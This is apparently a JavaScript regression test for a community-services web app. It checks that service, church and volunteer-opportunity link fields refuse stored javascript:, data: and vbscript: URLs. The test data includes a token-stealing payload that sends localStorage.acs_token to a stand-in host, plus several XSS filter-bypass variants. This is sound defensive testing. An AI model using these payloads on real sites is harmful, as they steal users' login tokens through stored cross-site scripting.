// A service's contactInfo.website was a bare String: a team leader stored
// "javascript:fetch(...)" through POST/PUT /api/services or /api/admin/services,
// and anonymous GET /api/services/public/:id served it to the public site, which
// renders it as <a href>. Every other link a user types (church, conference and
// union websites, a volunteer opportunity's application link) was the same.
// Adapted from the OWASP review (adv-2 a1, adv-3 62).
const { run } = require('./_harness');

const EVIL = "javascript:fetch('https://evil.invalid/?t='+localStorage.acs_token)";
// Browsers ignore case and leading spaces, and drop tabs and newlines in a scheme.
const TRICKS = ['JaVaScRiPt:alert(document.domain)', '  javascript:alert(1)', 'java\tscript:alert(1)', 'java\nscript:alert(1)', 'data:text/html,<script>alert(1)</script>', 'vbscript:msgbox(1)'];

run('51 a stored javascript: link is served to the public site', async (ctx, r) => {
  const { orgs: o, users: u } = ctx;
  const ServiceType = require('../../models/ServiceType');
  const Service = require('../../models/Service');
  await ServiceType.create({ name: 'Food', value: 'food_bank', isActive: true, createdBy: u.superAdmin._id });
  const leader = ctx.as(await ctx.login(u.teamLeaderA1x.email));
  const churchAdmin = ctx.as(await ctx.login(u.churchAdminA1x.email));
  const website = async (id) => (await Service.findById(id).lean())?.contactInfo?.website;

  const viaAdmin = await leader.post('/api/admin/services').send({
    name: 'Food pantry', type: 'food_bank', teamId: String(o.teamA1x._id), contactInfo: { website: EVIL },
  });
  const viaHier = await churchAdmin.post('/api/services').send({
    name: 'Soup kitchen', type: 'food_bank', teamId: String(o.teamA1x._id), contactInfo: { website: EVIL },
  });
  r.step('team leader POST /api/admin/services and church admin POST /api/services with contactInfo.website=javascript:...',
    `HTTP ${viaAdmin.status} / ${viaHier.status}`, 'HTTP 400 both', viaAdmin.status < 300 || viaHier.status < 300);

  // An existing service, edited through both update routes.
  const svc = await new Service({ name: 'Op shop', teamId: o.teamA1x._id, type: 'food_bank', createdBy: u.superAdmin._id }).save();
  const stored = [];
  for (const bad of [EVIL, ...TRICKS]) {
    const a = await leader.put(`/api/admin/services/${svc._id}`).send({ contactInfo: { website: bad } });
    const b = await churchAdmin.put(`/api/services/${svc._id}`).send({ contactInfo: { website: bad } });
    const now = await website(svc._id);
    if (now && !/^https?:\/\//i.test(now)) stored.push(`${JSON.stringify(bad)} (HTTP ${a.status}/${b.status})`);
  }
  r.step('PUT /api/admin/services/:id and PUT /api/services/:id with javascript:, JaVaScRiPt:, leading spaces, tab, newline, data:, vbscript:',
    stored.length ? `stored: ${stored.join(', ')}` : 'none stored',
    'every one refused', stored.length > 0);

  await Service.updateOne({ _id: svc._id }, { $set: { 'contactInfo.website': EVIL } }); // as if stored before the fix
  const pub = await ctx.agent.get(`/api/services/public/${svc._id}`);
  r.info(`(a row stored before the fix is still served: public website=${JSON.stringify(pub.body?.data?.contactInfo?.website)}; the sites render only safe links)`);

  const church = await churchAdmin.put(`/api/churches/${o.churchA1x._id}`).send({ contact: { website: 'JaVaScRiPt:alert(1)' } });
  const churchSite = (await ctx.models.Church.findById(o.churchA1x._id).lean()).contact?.website;
  r.step('church admin A1x: PUT /api/churches/<own church> with contact.website=JaVaScRiPt:alert(1)',
    `HTTP ${church.status}; stored ${JSON.stringify(churchSite)}`, 'HTTP 400; nothing stored', /^javascript:/i.test(churchSite || ''));

  const opp = await churchAdmin.post('/api/admin/volunteer-opportunities').send({
    title: 'Driver', description: 'Deliver food parcels', serviceId: String(svc._id),
    applicationProcess: { method: 'online_form', applicationLink: EVIL },
  });
  const VolunteerRole = require('../../models/VolunteerRole');
  const oppLink = (await VolunteerRole.findOne({ title: 'Driver' }).lean())?.applicationProcess?.applicationLink;
  r.step('church admin A1x: POST /api/admin/volunteer-opportunities with applicationProcess.applicationLink=javascript:...',
    `HTTP ${opp.status}; stored ${JSON.stringify(oppLink)}`, 'HTTP 400; nothing stored', opp.status !== 400 || Boolean(oppLink));

  // Real links keep working.
  const ok = await leader.put(`/api/admin/services/${svc._id}`).send({ contactInfo: { website: ' https://pantry.example.org/hours ' } });
  const okHier = await churchAdmin.put(`/api/services/${svc._id}`).send({ contactInfo: { website: 'HTTP://Pantry.Example.org' } });
  const okChurch = await churchAdmin.put(`/api/churches/${o.churchA1x._id}`).send({ contact: { website: 'https://church.example.org' } });
  const cleared = await churchAdmin.put(`/api/services/${svc._id}`).send({ contactInfo: { website: '' } });
  r.step('the same callers save https://pantry.example.org/hours (with stray spaces), HTTP://Pantry.Example.org, a church https link, then clear the website',
    `HTTP ${ok.status} / ${okHier.status} / ${okChurch.status} / ${cleared.status}; website now ${JSON.stringify(await website(svc._id))}`,
    'HTTP 200 each', [ok, okHier, okChurch, cleared].some((res) => res.status !== 200));
});
